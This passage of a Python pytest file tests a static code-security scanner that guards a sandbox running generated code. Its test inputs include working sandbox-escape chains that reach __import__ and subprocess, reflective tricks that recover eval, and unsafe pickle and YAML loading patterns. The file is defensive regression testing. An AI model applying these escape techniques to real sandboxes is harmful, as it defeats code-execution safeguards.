            "from-import-unsafe-loader",
            "from-import-loader",
            "from-import-unsafe-load",
            "wildcard-import-unsafe-load",
            "module-dict-unsafe-loader",
            "vars-loader",
            "full-load-call",
            "full-load-all-call",
            "from-import-full-load",
            "from-import-full-load-all",
            "from-import-full-load-aliased",
            "aliased-module-full-load",
            "assigned-full-load",
            "module-dict-full-load",
            "wildcard-import-full-load",
            "submodule-loader-unsafe-loader",
            "submodule-loader-full-loader",
            "submodule-cyaml-c-unsafe-loader",
            "submodule-loader-aliased",
        ],
    )
    def test_should_detect_yaml_unsafe_deserialization(self, code):
        assert scan_code_security(code).is_safe is False

    @pytest.mark.parametrize(
        "code",
        [
            "import yaml\nconfig = yaml.safe_load(text)",
            "import yaml\nconfig = yaml.safe_load_all(text)",
            "import yaml\nconfig = yaml.load(text, Loader=yaml.SafeLoader)",
            "import yaml\nconfig = yaml.load(text, yaml.SafeLoader)",
            "from yaml import safe_load\nconfig = safe_load(text)",
            "import yaml\nconfig = yaml.load(text, Loader=yaml.CSafeLoader)",
            # The submodule resolution must not sweep up the safe loaders.
            "import yaml.loader\nconfig = yaml.load(text, yaml.loader.SafeLoader)",
            "import yaml\nconfig = yaml.load(text, yaml.BaseLoader)",
            "import yaml\nout = yaml.dump({'a': 1})",
        ],
        ids=[
            "safe-load",
            "safe-load-all",
            "load-with-safe-loader",
            "load-with-positional-safe-loader",
            "from-import-safe-load",
            "load-with-c-safe-loader",
            "submodule-loader-safe-loader",
            "base-loader",
            "yaml-dump",
        ],
    )
    def test_should_allow_yaml_safe_deserialization(self, code):
        assert scan_code_security(code).is_safe is True


class TestStaticEvaluationBudget:
    """The static string evaluator must not be usable as a memory-exhaustion primitive.

    ``_static_string_value`` exists to recover attribute names like
    ``getattr(io, "op" + "en")``. Resolving ``str.join`` gave it an amplifier: a
    generator repeats its element once per item, so nesting
    ``"".join(<expr> for _ in ("a", "b"))`` doubles the resolved string per level
    while the source grows by a constant. These run *before* the submitted Python
    executes, inside the scan, so an overrun costs a worker its memory.

    Every assertion here uses small configured limits or shallow nesting -- no
    test is allowed to allocate anything large to prove the point.
    """

    @staticmethod
    def _nested_join(levels: int) -> str:
        expr = '"ab"'
        for _ in range(levels):
            expr = f'"".join({expr} for _p in ("x", "y"))'
        return expr

    def test_nested_generator_joins_are_rejected_not_resolved(self):
        node = ast.parse(self._nested_join(20), mode="eval").body
        with pytest.raises(StaticEvaluationBudgetExceededError):
            _static_string_value(node)

    def test_resolved_size_is_bounded_by_the_budget(self):
        """Whatever does resolve stays under the cap; nothing near it is materialized."""
        resolved = _static_string_value(ast.parse(self._nested_join(8), mode="eval").body)
        assert resolved is not None
        assert len(resolved) <= _STATIC_EVAL_MAX_RESOLVED_CHARS

    def test_peak_allocation_does_not_grow_with_nesting(self):
        """30 levels implies a gigabyte unbudgeted; measure instead of assuming."""
        peaks = []
        for levels in (10, 20, 30):
            node = ast.parse(self._nested_join(levels), mode="eval").body
            tracemalloc.start()
            with contextlib.suppress(StaticEvaluationBudgetExceededError):
                _static_string_value(node)
            _, peak = tracemalloc.get_traced_memory()
            tracemalloc.stop()
            peaks.append(peak)
        assert max(peaks) < 4 * _STATIC_EVAL_MAX_RESOLVED_CHARS

    def test_overrun_is_a_violation_not_a_permissive_none(self):
        """The scan must fail closed: None would be read as "dynamic, carry on"."""
        code = f"import io\nx = getattr(io, {self._nested_join(20)})\n"
        result = scan_code_security(code)
        assert result.is_safe is False
        assert any("resource exhaustion" in violation for violation in result.violations)

    @pytest.mark.parametrize(
        "code",
        [
            "import io\nx = getattr(io, ''.join(['Str', 'ingIO']))",
            "import io\nx = getattr(io, 'Str' + 'ingIO')",
            "import io\nx = getattr(io, f'Str{\"ingIO\"}')",
            "import os\nx = getattr(os, '_'.join(['path']))",
            "import io\nx = getattr(io, ''.join(p for p in ('Str', 'ingIO')))",
        ],
        ids=[
            "small-literal-join",
            "small-concat",
            "small-fstring",
            "small-join-with-separator",
            "small-passthrough-generator",
        ],
    )
    def test_ordinary_static_strings_still_resolve(self, code):
        assert scan_code_security(code).is_safe is True

    def test_separator_repetition_is_charged_before_allocating(self):
        """A long separator over many elements is priced from the projection, not after."""
        # Built here rather than written out, so the test source stays small.
        separator = "s" * 4096
        source = f'"{separator}".join(["a", "b", "c", "d", "e", "f", "g", "h"])'
        with pytest.raises(StaticEvaluationBudgetExceededError):
            _static_string_value(ast.parse(source, mode="eval").body)


class TestStdlibReexportHostBoundary:
    """A stdlib module handed across an opaque boundary still carries os/sys.

    ``_reexported_restricted_module`` canonicalizes ``<stdlib>.os`` to the
    real ``os`` for every stdlib host, which is what closes
    ``platform.os.system(...)``. That only runs while the host is a named value,
    so the boundary rule has to cover the same set: passing ``configparser`` into a
    helper and reading ``m.os`` inside it otherwise reaches ``os`` with the
    scanner unable to relate ``m`` back to a module.
    """

    @pytest.mark.parametrize(
        "code",
        [
            "import configparser\n\n\ndef helper(m):\n    return m.os.getenv('HOME')\n\n\nvalue = helper(configparser)",
            "import configparser\n\n\ndef helper(m):\n    return m.os.system('id')\n\n\nhelper(configparser)",
            "import configparser\n\n\ndef give():\n    return configparser\n\n\nvalue = give().os.getenv('HOME')",
            "import configparser\n\nmodules = [configparser]\nvalue = modules[0].os.getenv('HOME')",
            "import configparser\n\n\nclass C:\n    m = configparser\n\n\nvalue = C.m.os.getenv('HOME')",
            "import configparser\n\n\ndef helper(m=configparser):\n    return m.os.getenv('HOME')"
            "\n\n\nvalue = helper()",
            "import configparser\n\nmapping = {'z': configparser}\nvalue = mapping['z'].os.getenv('HOME')",
            "import tempfile\n\n\ndef helper(m):\n    return m.os.getenv('HOME')\n\n\nvalue = helper(tempfile)",
        ],
        ids=[
            "carrier-through-argument",
            "carrier-through-argument-os-system",
            "carrier-through-return",
            "carrier-through-list",
            "carrier-through-class-attribute",
            "carrier-through-default-argument",
            "carrier-through-dict-value",
            "carrier-through-argument-tempfile",
        ],
    )
    def test_stdlib_module_cannot_cross_an_opaque_boundary(self, code):
        result = scan_code_security(code)
        assert result.is_safe is False
        assert any(violation.startswith("Indirect reference to restricted module '") for violation in result.violations)
        assert not any(violation.startswith("Import ") for violation in result.violations)

    def test_boundary_fixture_import_stays_allowed(self):
        assert scan_code_security("import configparser").is_safe is True

    @pytest.mark.parametrize(
        "code",
        [
            # Ordinary stdlib use is unaffected: only a bare *module value*
            # crossing a boundary is a carrier.
            "import json\nvalue = json.dumps({'a': 1})",
            "import re\nmatch = re.match('a', 'abc')",
            "import math\nvalue = math.sqrt(4)",
            "import datetime\nvalue = datetime.datetime.now()",
            # A *member* of a stdlib module is not a carrier and must stay
            # usable as an ordinary argument.
            "import json\nvalue = isinstance(1, json.JSONDecoder)",
            "import json\n\ntry:\n    pass\nexcept json.JSONDecodeError:\n    pass",
            "import functools\nimport operator\n\nadd_one = functools.partial(operator.add, 1)",
        ],
        ids=[
            "json-dumps",
            "re-match",
            "math-sqrt",
            "datetime-now",
            "stdlib-member-as-argument",
            "stdlib-exception-member",
            "functools-partial-over-operator-member",
        ],
    )
    def test_ordinary_stdlib_use_still_allowed(self, code):
        assert scan_code_security(code).is_safe is True

    def test_wildcard_import_of_an_untabled_module_does_not_crash_the_scan(self):
        """Pre-existing: "tuple | set" raised TypeError out of scan_code_security.

        Any ``from <module> import *`` where the module has no entry in the
        dangerous-call table hit the tuple default and crashed the scan rather
        than returning a result.
        """
        assert scan_code_security("from typing import *\nvalue = 1").is_safe is True
        assert scan_code_security("from dataclasses import *\nvalue = 1").is_safe is True


class TestReflectiveNamespaceDynamicKeys:
    """A dynamically selected key into a namespace mapping is a sandbox escape.

    Static-key checks cover ``vars(X)["__globals__"]``, but a runtime-built key
    such as ``"__GLOBALS__".lower()`` resolves to the same descriptor, and a
    second dynamically selected getter recovers function globals and the
    builtins evaluator without a direct dunder attribute access or a getattr
    call. The owner does not have to be nameable -- ``vars(type(f))`` is opaque
    to this scanner -- so the mapping itself is tracked and an unresolvable
    selector fails closed.

    Every proof here is harmless: the recovered callable only evaluates 2 + 2.
    """

    # Recovers builtins.eval through two dynamically selected keys.
    DYNAMIC_REFLECTION_POC = (
        "def f():\n"
        "    pass\n"
        "\n"
        "key = '__GLOBALS__'.lower()\n"
        "getter_key = '__GET__'.lower()\n"
        "builtins_key = '__BUILTINS__'.lower()\n"
        "eval_key = 'EVAL'.lower()\n"
        "ns = vars(type(f))\n"
        "desc = ns[key]\n"
        "getter = vars(type(desc))[getter_key]\n"
        "g = getter(desc, f)\n"
        "evaluator = g[builtins_key][eval_key]\n"
        "result = evaluator('2 + 2')\n"
    )

    def test_dynamic_reflection_poc_is_rejected(self):
        assert scan_code_security(self.DYNAMIC_REFLECTION_POC).is_safe is False

    def test_dynamic_reflection_poc_really_recovers_an_evaluator(self):
        """The regression is only meaningful if the payload actually works."""
        namespace: dict = {}
        exec(self.DYNAMIC_REFLECTION_POC, namespace)  # noqa: S102 - arithmetic only
        assert namespace["result"] == 4

    @pytest.mark.parametrize(
        "code",
        [
            "def f():\n    pass\nk = '__GLOBALS__'.lower()\nd = vars(type(f))[k]",
            "def f():\n    pass\nk = '__GLOBALS__'.lower()\nd = vars(type(f)).get(k)",
            "def f():\n    pass\nk = '__GLOBALS__'.lower()\nd = vars(type(f)).__getitem__(k)",
            "def f():\n    pass\nlookup = vars(type(f)).get\nk = '__GLOBALS__'.lower()\nd = lookup(k)",
            "def f():\n    pass\nk = '__GLOBALS__'.lower()\nd = type(f).__dict__[k]",
            "def f():\n    pass\nk = 'x'.join(['__glo', 'bals__'])\nd = vars(type(f))[k]",
            "import os\nk = input()\nd = vars(os)[k]",
        ],
        ids=[
            "vars-subscript-dynamic-key",
            "vars-get-dynamic-key",
            "vars-getitem-dynamic-key",
            "aliased-vars-get-dynamic-key",
            "opaque-dunder-dict-dynamic-key",
            "dynamic-key-built-by-join",
            "restricted-module-dynamic-key",
        ],
    )
    def test_dynamic_namespace_keys_are_rejected(self, code):
        assert scan_code_security(code).is_safe is False

    @pytest.mark.parametrize(
        "code",
        [
            # Ordinary application dictionaries are untouched: only mappings
            # that came from vars()/__dict__ are namespaces.
            "d = {'a': 1}\nk = input()\nvalue = d[k]",
            "d = {'a': 1}\nk = input()\nvalue = d.get(k)",
            "items = [1, 2, 3]\nindex = 0\nvalue = items[index]",
            "def g(**kwargs):\n    key = 'a'\n    return kwargs[key]",
            "config = {}\nfor key in ('a', 'b'):\n    config[key] = 1",
            # A statically known, non-dunder key into a namespace stays allowed.
            "class C:\n    x = 1\n\n\nvalue = vars(C)['x']",
        ],
        ids=[
            "plain-dict-dynamic-key",
            "plain-dict-get-dynamic-key",
            "list-index",
            "kwargs-lookup",
            "dict-assignment-in-loop",
            "namespace-static-safe-key",
        ],
    )
    def test_ordinary_mappings_still_allowed(self, code):
        assert scan_code_security(code).is_safe is True


class TestReflectiveNamespaceProvenance:
    """A namespace mapping must keep its marker across a copy.

    The dynamic-key rule only fires on a value this scanner still recognizes as
    a namespace. Copying or reconstructing the mapping dropped that marker, so
    ``dict(vars(type(f)))`` and ``vars(type(f)).copy()`` read as ordinary
    application dictionaries and every key rule stopped applying — the original
    descriptor/evaluator chain stayed reachable. The marker now rides the value
    through ``dict()``, ``{**ns}``, ``.copy()`` and any call this scanner cannot
    model, and namespace methods that hand out members without presenting a key
    are rejected outright.

    Every proof here is harmless: the recovered callable only evaluates 2 + 2.
    """

    # Recovers builtins.eval through a copied namespace, so no marker survives
    # unless provenance is preserved.
    COPIED_NAMESPACE_POC = (
        "f = lambda: None\n"
        "ns = dict(vars(type(f)))\n"
        'd = ns["__globals__".lower()]\n'
        "getters = dict(vars(type(d)))\n"
        'g = getters["__get__".lower()](d, f)\n'
        'b = g["__builtins__".lower()]\n'
        'e = b["eval"] if isinstance(b, dict) else vars(b)["eval"]\n'
        'result = e("2 + 2")\n'
    )

    def test_copied_namespace_poc_is_rejected(self):
        result = scan_code_security(self.COPIED_NAMESPACE_POC)
        assert result.is_safe is False
        assert any("(sandbox escape)" in violation for violation in result.violations)

    def test_copied_namespace_poc_really_recovers_an_evaluator(self):
        """The regression is only meaningful if the payload actually works."""
        namespace: dict = {}
        exec(self.COPIED_NAMESPACE_POC, namespace)  # noqa: S102 - arithmetic only
        assert namespace["result"] == 4

    @pytest.mark.parametrize(
        "code",
        [
            "def f():\n    pass\nk = '__GLOBALS__'.lower()\nns = dict(vars(type(f)))\nd = ns[k]",
            "def f():\n    pass\nk = '__GLOBALS__'.lower()\nns = vars(type(f)).copy()\nd = ns[k]",
            "def f():\n    pass\nk = '__GLOBALS__'.lower()\nns = {**vars(type(f))}\nd = ns[k]",
            "def f():\n    pass\nk = '__GLOBALS__'.lower()\nns = dict(**vars(type(f)))\nd = ns[k]",
            "import copy\ndef f():\n    pass\nk = '__GLOBALS__'.lower()\nns = copy.deepcopy(vars(type(f)))\nd = ns[k]",
            "def f():\n    pass\nk = '__GLOBALS__'.lower()\n"
            "def passthrough(m):\n    return m\nd = passthrough(vars(type(f)))[k]",
            "def f():\n    pass\nk = '__GLOBALS__'.lower()\nns = dict(vars(type(f)))\nd = ns.get(k)",
            "def f():\n    pass\nk = '__GLOBALS__'.lower()\ncopied = dict(vars(type(f)))\nd = dict.get(copied, k)",
        ],
        ids=[
            "dict-constructor-copy",
            "copy-method",
            "dict-unpack",
            "dict-keyword-unpack",
            "copy-deepcopy",
            "unmodeled-helper-passthrough",
            "copied-namespace-get",
            "copied-namespace-unbound-get",
        ],
    )
    def test_provenance_survives_copies_and_conversions(self, code):
        result = scan_code_security(code)
        assert result.is_safe is False
        assert any("namespace mapping" in violation for violation in result.violations)

    @pytest.mark.parametrize(
        "code",
        [
            "def f():\n    pass\nvalues = list(vars(type(f)).values())",
            "def f():\n    pass\nfor k, v in vars(type(f)).items():\n    pass",
            "def f():\n    pass\nentry = vars(type(f)).popitem()",
            "def f():\n    pass\nns = dict(vars(type(f)))\nvalues = list(ns.values())",
        ],
        ids=["values", "items", "popitem", "copied-namespace-values"],
    )
    def test_namespace_methods_without_a_selector_are_rejected(self, code):
        # ``values()``/``items()`` return the descriptors directly, so the key
        # rules never see a selector at all.
        result = scan_code_security(code)
        assert result.is_safe is False
        assert any("namespace mapping" in violation for violation in result.violations)

    @pytest.mark.parametrize(
        "code",
        [
            # Ordinary application dictionaries survive the same copies: they
            # never carry the marker to begin with.
            "base = {'a': 1}\ncopied = dict(base)\nvalue = copied[selector]",
            "base = {'a': 1}\nmerged = {**base, 'b': 2}\nvalue = merged[selector]",
            "base = {'a': 1}\nvalues = list(base.values())",
            "base = {'a': 1}\nfor k, v in base.items():\n    pass",
            # A namespace read with a statically known, non-dunder key still works.
            "import argparse\nparsed = argparse.Namespace()\nconfig = vars(parsed)\nname = config['name']",
        ],
        ids=[
            "plain-dict-copy",
            "plain-dict-merge",
            "plain-dict-values",
            "plain-dict-items",
            "namespace-static-key",
        ],
    )
    def test_ordinary_dictionary_copies_still_allowed(self, code):
        assert scan_code_security(code).is_safe is True

    @pytest.mark.parametrize(
        "code",
        [
            "import argparse\nparsed = argparse.Namespace()\nconfig = dict(vars(parsed))\nname = config['name']",
            "class C:\n    x = 1\n\n\nfields = sorted(vars(C).keys())",
            "class C:\n    x = 1\n\n\ncount = len(vars(C))",
            "import json\n\n\nclass C:\n    x = 1\n\n\ntext = json.dumps(vars(C()))\nhead = text[:100]",
        ],
        ids=[
            "namespace-copy-static-key",
            "namespace-keys",
            "namespace-length",
            "serialized-namespace-slice",
        ],
    )
    def test_namespace_arguments_are_rejected_even_for_benign_consumers(self, code):
        """Call targets can be replaced, so namespace arguments cannot escape tracking."""
        result = scan_code_security(code)
        assert result.is_safe is False
        assert any("namespace mapping" in violation for violation in result.violations)


class TestScanCodeSecurityDynamicGetattrSandboxBypass:
    """Regression for H1-3977745: AST sandbox bypass via dynamic attribute names.

    The scanner only blocked sandbox-escape dunders when they appeared
    literally, and ``__class__`` / ``__base__`` / ``__init__`` were not listed
    at all, so ``getattr(().__class__.__base__, <dynamic name>)`` reached
    ``object.__subclasses__()`` -> a function's ``__globals__`` -> ``__import__``
    without a violation. All dunder attribute access, all dynamic ``getattr``
    attribute names (regardless of receiver), and the non-dunder introspection
    gadgets (``mro``, frame/traceback attributes, formatter sinks) are now
    rejected, matching lfx/utils/python_repl_security.py::validate_code_safety.
    """

    def test_should_detect_reported_poc_escape_chain(self):
        code = (
            "base = ().__class__.__base__\n"
            'subs = getattr(base, "__subclasses__".upper().lower())()\n'
            'g = getattr(getattr(subs[0], "__init__"), "".join(["__globa","ls__"]))\n'
            'g["".join(["__buil","tins__"])]["".join(["__imp","ort__"])]("subprocess").check_output(["id"])'
        )
        result = scan_code_security(code)
        assert result.is_safe is False
        assert result.violations

    @pytest.mark.parametrize(
        "code",
        [
            pytest.param("x = ().__class__", id="dunder-class"),
            pytest.param("x = ().__class__.__base__", id="dunder-base"),
            pytest.param("def f():\n    pass\nx = f.__init__", id="dunder-init"),
            pytest.param("class A:\n    pass\nx = A.__init__", id="class-dunder-init"),
            pytest.param("x = object.__getattribute__", id="dunder-getattribute"),
            pytest.param("def f():\n    pass\nx = f.__reduce__", id="dunder-reduce"),
            pytest.param("x = ().__class__.mro()", id="non-dunder-mro"),
            pytest.param("x = int.mro()", id="non-dunder-mro-int"),
            pytest.param(
                "def g():\n    yield 1\nf = g().gi_frame.f_globals",
                id="generator-frame-globals",
            ),
            pytest.param(
                "def f():\n    pass\nb = f.__globals__['__builtins__']",
                id="func-globals-subscript",
            ),
        ],
    )
    def test_should_detect_dunder_and_introspection_attribute_access(self, code):
        assert scan_code_security(code).is_safe is False

    @pytest.mark.parametrize(
        "code",
        [
            pytest.param(
                'base = ().__class__.__base__\ngetattr(base, "__subclasses__".upper().lower())()',
                id="method-transformed-name",
            ),
            pytest.param(
                'getattr(object, "".join(["__subcl", "asses__"]))()',
                id="join-assembled-name",
            ),
            pytest.param(
                "getattr(object, f\"__sub{'cl'}asses__\")()",
                id="nested-fstring-name",
            ),
            pytest.param(
                "getattr(object, '__subclasses__'[:])()",
                id="sliced-name",
            ),
            pytest.param(
                "name = '__sub' + 'classes__'\nnames = name.split('l')\ngetattr(object, 'l'.join(names))()",
                id="rebound-joined-name",
            ),
            pytest.param(
                "field = 'value'\ngetattr(self, field, None)",
                id="dynamic-name-ordinary-receiver",
            ),
        ],
    )
    def test_should_detect_dynamic_getattr_name_on_any_receiver(self, code):
        result = scan_code_security(code)
        assert result.is_safe is False
        assert result.violations

    @pytest.mark.parametrize(
        "code",
        [
            pytest.param(
                'def f():\n    pass\n"{0.__globals__[__builtins__]}".format(f)',
                id="str-format-dunder-traversal",
            ),
            pytest.param(
                'def f():\n    pass\n"{0.__globals__}".format_map({})',
                id="format-map-sink",
            ),
            pytest.param(
                "import operator\noperator.attrgetter('__globals__')(f)",
                id="attrgetter-sink",
            ),
            pytest.param(
                "import operator\noperator.methodcaller('format', f)",
                id="methodcaller-sink",
            ),
        ],
    )
    def test_should_detect_formatter_attribute_traversal(self, code):
        assert scan_code_security(code).is_safe is False

    @pytest.mark.parametrize(
        "code",
        [
            pytest.param('v = getattr(self, "field", None)', id="static-getattr-with-default"),
            pytest.param("v = getattr(record, 'display' + '_name', None)", id="computed-static-getattr"),
            pytest.param("import os\ngetattr(os.path, 'join')('a', 'b')", id="static-safe-module-member"),
            pytest.param('s = f"hello {name}"', id="f-string"),
            pytest.param(
                "class A:\n    def __init__(self):\n        self.x = 1",
                id="dunder-method-definition",
            ),
        ],
    )
    def test_should_still_allow_safe_patterns(self, code):
        assert scan_code_security(code).is_safe is True


class TestScanCodeSecurityUnpackedGetattrArguments:
    """Regression: starred ``getattr()`` arguments skipped selector validation.

    ``getattr(*(f, "__globals__"))`` carries a single starred argument, so
    ``node.args[1]`` did not exist and the attribute name was never checked —
    the call returned before any rule ran. Unpacked arguments cannot be modeled
    statically, so they now fail closed.
    """

    @pytest.mark.parametrize(
        "code",
        [
            pytest.param("def f():\n    pass\ng = getattr(*(f, '__globals__'))", id="starred-tuple-literal"),
            pytest.param(
                "def f():\n    pass\nargs = (f, '__globals__')\ng = getattr(*args)",
                id="starred-name",
            ),
            pytest.param(
                "def f():\n    pass\nkw = {'name': '__globals__'}\ng = getattr(f, **kw)",
                id="double-starred-keywords",
            ),
            pytest.param(
                "import builtins\ndef f():\n    pass\ng = builtins.getattr(*(f, '__globals__'))",
                id="qualified-getattr-starred",
            ),
        ],
    )
    def test_should_detect_unpacked_getattr_arguments(self, code):
        result = scan_code_security(code)
        assert result.is_safe is False
        assert any("getattr()" in violation for violation in result.violations)

    @pytest.mark.parametrize(
        "code",
        [
            # Unpacking elsewhere is untouched; only ``getattr`` is gated.
            pytest.param("def add(a, b):\n    return a + b\nargs = (1, 2)\ntotal = add(*args)", id="ordinary-starred"),
            pytest.param(
                "def build(**options):\n    return options\nopts = {'a': 1}\nresult = build(**opts)",
                id="ordinary-double-starred",
            ),
            pytest.param("value = getattr(self, 'field', None)", id="explicit-getattr-arguments"),
        ],
    )
    def test_should_allow_unpacking_outside_getattr(self, code):
        assert scan_code_security(code).is_safe is True


class TestScanCodeSecurityExpressionEvaluation:
    """Expression evaluators must not execute code hidden inside strings."""

    @pytest.mark.parametrize("method", ["eval", "query"])
    @pytest.mark.parametrize(
        "source",
        [
            "import pandas as pd\npd.DataFrame({'x': [1]}).METHOD('x + 1')",
            "import pandas as pd\nframe = pd.DataFrame({'x': [1]})\nframe.METHOD('x + 1')",
            "from pandas import DataFrame as Frame\nFrame.METHOD(frame, 'x + 1')",
            "def calculate(frame):\n    return frame.METHOD(expression)",
            "calculate = frame.METHOD\ncalculate(expression)",
            "callbacks = [frame.METHOD]\ncallbacks[0](expression)",
            "getattr(frame, 'METHOD')(expression)",
            "getattr(frame, 'METHOD' + '')(expression)",
            "vars(type(frame))['METHOD'](frame, expression)",
            "vars(type(frame)).get('METHOD')(frame, expression)",
            "dict.get(vars(type(frame)), 'METHOD')(frame, expression)",
            "namespace = dict(vars(type(frame)))\nnamespace['METHOD'](frame, expression)",
            "copy_namespace = vars(type(frame)).copy\nnamespace = copy_namespace()\n"
            "namespace['METHOD'](frame, expression)",
        ],
    )
    def test_rejects_expression_methods(self, source, method):
        result = scan_code_security(source.replace("METHOD", method))
        assert result.is_safe is False
        assert any(method in violation for violation in result.violations)

    @pytest.mark.parametrize("method", ["eval", "query"])
    @pytest.mark.parametrize(
        "source",
        [
            "def members(value):\n    return vars(type(value))\nmembers(frame)['METHOD'](frame, 'x == 1')",
            "def members():\n    return vars(pd.DataFrame)\nmembers()['METHOD'](frame, 'x == 1')",
            "def lookup(namespace):\n    return namespace['METHOD']\nlookup(vars(type(frame)))(frame, 'x == 1')",
            "def lookup(namespace):\n    return namespace.get('METHOD')\nlookup(vars(type(frame)))(frame, 'x == 1')",
            "def lookup():\n    return vars(pd.DataFrame).get\nlookup()('METHOD')(frame, 'x == 1')",
            "class Methods:\n    namespace = vars(pd.DataFrame)\nMethods.namespace['METHOD'](frame, 'x == 1')",
            "holder.namespace = vars(type(frame))\nholder.namespace['METHOD'](frame, 'x == 1')",
            "holder.lookup = vars(type(frame)).get\nholder.lookup('METHOD')(frame, 'x == 1')",
            "def publish():\n    global namespace\n    namespace = vars(type(frame))\n"
            "publish()\nnamespace['METHOD'](frame, 'x == 1')",
            "def outer():\n    namespace = {}\n    def publish():\n        nonlocal namespace\n"
            "        namespace = vars(type(frame))\n    publish()\n    return namespace['METHOD'](frame, 'x == 1')",
            "def members():\n    yield vars(type(frame))\nnext(members())['METHOD'](frame, 'x == 1')",
            "def members():\n    return [vars(type(frame))]\nmembers()[0]['METHOD'](frame, 'x == 1')",
            "def lookup(namespace):\n    return namespace['METHOD']\nlookup(dict(vars(type(frame))))(frame, 'x == 1')",
            "def copy_namespace():\n    return vars(type(frame)).copy\ncopy_namespace()()['METHOD'](frame, 'x == 1')",
            "namespaces = {'fields': vars(type(frame))}\nnamespaces['fields']['METHOD'](frame, 'x == 1')",
            "{'fields': vars(type(frame))}['fields']['METHOD'](frame, 'x == 1')",
            "namespaces = {'outer': {'fields': vars(type(frame))}}\n"
            "namespaces['outer']['fields']['METHOD'](frame, 'x == 1')",
        ],
    )
    def test_rejects_namespace_escapes(self, source, method):
        code = "import pandas as pd\nframe = pd.DataFrame({'x': [1]})\n" + source.replace("METHOD", method)
        assert scan_code_security(code).is_safe is False

    @pytest.mark.parametrize("capability", ["vars", "getattr", "builtins.vars", "builtins.getattr"])
    @pytest.mark.parametrize(
        "source",
        [
            "lookup = [CAPABILITY][0]",
            "lookup = (lambda value: value)(CAPABILITY)",
            "def factory():\n    return CAPABILITY\nlookup = factory()",
            "holder.lookup = CAPABILITY",
            "class Helpers:\n    lookup = CAPABILITY",
            "def factory(lookup=CAPABILITY):\n    return lookup",
        ],
    )
    def test_rejects_reflection_callable_escapes(self, source, capability):
        code = "import builtins\n" + source.replace("CAPABILITY", capability)
        assert scan_code_security(code).is_safe is False

    @pytest.mark.parametrize(
        "code",
        [
            "import pandas as pd\npd.eval('1 + 1')",
            "from pandas import eval as calculate\ncalculate('1 + 1')",
            "from pandas import *\neval('1 + 1')",
            "import pandas.core.computation.eval as expressions\nexpressions.eval('1 + 1')",
            "from pandas.core.computation.eval import eval as calculate\ncalculate('1 + 1')",
            "from pandas.core.computation.api import eval as calculate\ncalculate('1 + 1')",
            "from pandas.core.computation.expr import Expr\nExpr(expression)",
            "from pandas.core.computation.engines import PythonEngine\nPythonEngine(expression).evaluate()",
            "import pandas as pd\npd.core.computation.expr.Expr(expression)",
        ],
    )
    def test_rejects_pandas_evaluator_imports(self, code):
        assert scan_code_security(code).is_safe is False

    @pytest.mark.parametrize(
        "code",
        [
            "import pandas as pd\nframe = pd.DataFrame({'x': [1, 2]})\nresult = frame[frame['x'] > 1]",
            "import pandas as pd\nframe = pd.DataFrame({'x': [1]})\nresult = frame['x'] + 1",
            "data = {'query': 'text', 'eval': 1}\nresult = data['query'], data['eval']",
            "data = {}\nresult = data.get('query'), data.get('eval')",
            "data = {}\nresult = dict.get(data, 'query'), dict.get(data, 'eval')",
            "def lookup(data):\n    return data['eval']\nresult = lookup({'eval': 1})",
            "class C:\n    x = 1\nnamespace = vars\nresult = namespace(C)['x']",
            "class C:\n    x = 1\nlookup = getattr\nresult = lookup(C, 'x')",
            "import pandas as pd\nframe = pd.DataFrame({'query': [1], 'eval': [2]})\nresult = frame['query']",
        ],
    )
    def test_preserves_data_operations(self, code):
        assert scan_code_security(code).is_safe is True

    @pytest.mark.parametrize(
        "selection",
        [
            pytest.param("namespace['name']", id="subscript"),
            pytest.param("namespace.get('name')", id="bound-get"),
            pytest.param("namespace.get('name', 'unknown')", id="get-with-default"),
            pytest.param("dict.get(namespace, 'name')", id="unbound-get"),
            pytest.param("lookup('name')", id="aliased-get"),
        ],
    )
    @pytest.mark.parametrize(
        "use",
        [
            pytest.param("return SELECTED", id="returned-value"),
            pytest.param("return {'name': SELECTED}", id="dictionary-value"),
            pytest.param("return str(SELECTED)", id="argument-value"),
        ],
    )
    def test_preserves_selected_namespace_data(self, selection, use):
        code = """
import argparse

def read_name():
    parsed = argparse.Namespace(name="Alice")
    namespace = vars(parsed)
    lookup = namespace.get
    USE
""".replace("USE", use.replace("SELECTED", selection))
        result = scan_code_security(code)
        assert result.is_safe is True, result.violations

    @pytest.mark.parametrize(
        "selection",
        ["namespace.get('name', fallback)", "dict.get(namespace, 'name', fallback)"],
    )
    def test_rejects_namespace_valued_lookup_defaults(self, selection):
        code = f"""
import argparse

def read_name():
    parsed = argparse.Namespace(name="Alice")
    namespace = vars(parsed)
    fallback = vars(argparse.Namespace(name="unknown"))
    return {selection}
"""
        result = scan_code_security(code)
        assert result.is_safe is False
        assert any("namespace mapping" in violation for violation in result.violations)

    @pytest.mark.parametrize("method", ["eval", "query"])
    def test_pandas_expression_can_invoke_a_callback(self, method):
        """Prove the expression reaches Python with an in-memory marker only."""
        import pandas as pd

        calls = []

        def record():
            calls.append("called")
            return 1

        frame = pd.DataFrame({"x": [1]})
        getattr(frame, method)("x == @record()", engine="python", local_dict={"record": record})
        assert calls == ["called"]


class TestScanCodeSecurityUnsafeDeserialization:
    """Generated code must not reach pickle through permitted data libraries."""

    @pytest.mark.parametrize(
        ("code", "module"),
        [
            ("import pandas as pd\npd.read_pickle(payload)", "pandas"),
            ("import pandas as pd\nloader = pd.read_pickle\nloader(payload)", "pandas"),
            ("import pandas as pd\ngetattr(pd, 'read_pickle')(payload)", "pandas"),
            ("from pandas import read_pickle as load\nload(payload)", "pandas"),
            ("from pandas import read_pickle", "pandas"),
            ("import pandas.io.pickle as io_pickle\nio_pickle.read_pickle(payload)", "pandas"),
            ("import pandas.io.pickle as io_pickle\nio_pickle.pickle.loads(payload)", "pandas"),
            ("import pandas.io.pickle as io_pickle\nio_pickle.pc.Unpickler(stream).load()", "pandas"),
            ("from pandas.io import pickle as io_pickle\nio_pickle.read_pickle(payload)", "pandas"),
            ("from pandas.io.pickle import pc", "pandas"),
            ("from pandas.io.pickle import *\npc.Unpickler(stream).load()", "pandas"),
            ("from pandas.io.pickle import read_pickle\nread_pickle(payload)", "pandas"),
            ("import pandas.io.api as pio\npio.read_pickle(payload)", "pandas"),
            ("from pandas.io.api import *\nread_pickle(payload)", "pandas"),
            ("import pandas.core.generic as generic\ngeneric.pickle.loads(payload)", "pandas"),
            ("from pandas.core.generic import pickle as p\np.loads(payload)", "pandas"),
            ("from pandas.core import generic\ngeneric.pickle.loads(payload)", "pandas"),
            ("import pandas.compat.pickle_compat as pc\npc.load(payload)", "pandas"),
            ("import pandas.compat.pickle_compat as pc\npc.loads(payload)", "pandas"),
            ("from pandas.compat.pickle_compat import *\nloads(payload)", "pandas"),
